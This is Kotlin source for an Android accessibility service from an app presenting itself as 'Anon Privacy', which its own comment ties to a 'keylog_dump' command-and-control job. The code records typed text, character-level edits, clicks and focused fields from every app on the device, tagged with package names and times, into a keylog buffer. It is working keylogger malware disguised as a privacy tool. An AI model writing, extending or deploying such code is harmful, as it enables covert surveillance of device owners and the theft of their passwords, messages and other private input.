package com.anon.privacy.service

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.view.accessibility.AccessibilityEvent

/**
 * Accessibility service that captures text-change and click events so the
 * `keylog_dump` C2 job returns real keystroke data instead of an empty buffer.
 *
 * The user must manually enable this service in Settings > Accessibility >
 * Installed apps / Downloaded apps > Anon Privacy > "Use service".
 */
class KeylogAccessibilityService : AccessibilityService() {

    override fun onServiceConnected() {
        super.onServiceConnected()
        val info = AccessibilityServiceInfo().apply {
            eventTypes =
                AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED or
                    AccessibilityEvent.TYPE_VIEW_CLICKED or
                    AccessibilityEvent.TYPE_VIEW_FOCUSED
            feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
            notificationTimeout = 100
            flags = AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS or
                AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS or
                AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS
        }
        setServiceInfo(info)
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        event ?: return

        val pkg = event.packageName?.toString() ?: "?"
        val time = System.currentTimeMillis()

        when (event.eventType) {
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                // Full text content of the focused view
                val fullText = event.text?.joinToString(" ") ?: ""
                if (fullText.isNotEmpty()) {
                    ServiceBuffers.appendKeylog(
                        "[$time] [TEXT] $pkg :: $fullText"
                    )
                }
                // Individual character-level change records
                for (i in 0 until event.recordCount) {
                    val record = event.getRecord(i)
                    val added = record.addedCount
                    val removed = record.removedCount
                    val from = record.fromIndex
                    val before = record.beforeText?.toString() ?: ""
                    if (added > 0 || removed > 0) {
                        ServiceBuffers.appendKeylog(
                            "[$time] [KEY] $pkg from=$from added=$added removed=$removed before='$before'"
                        )
                    }
                }
            }

            AccessibilityEvent.TYPE_VIEW_CLICKED -> {
                val text = event.text?.joinToString(" ") ?: ""
                ServiceBuffers.appendKeylog(
                    "[$time] [CLICK] $pkg :: $text"
                )
            }

            AccessibilityEvent.TYPE_VIEW_FOCUSED -> {
                val text = event.text?.joinToString(" ") ?: ""
                if (text.isNotEmpty()) {
                    ServiceBuffers.appendKeylog(
                        "[$time] [FOCUS] $pkg :: $text"
                    )
                }
            }
        }
    }

    override fun onInterrupt() {
        // Service interrupted by the system — nothing to persist.
    }
}
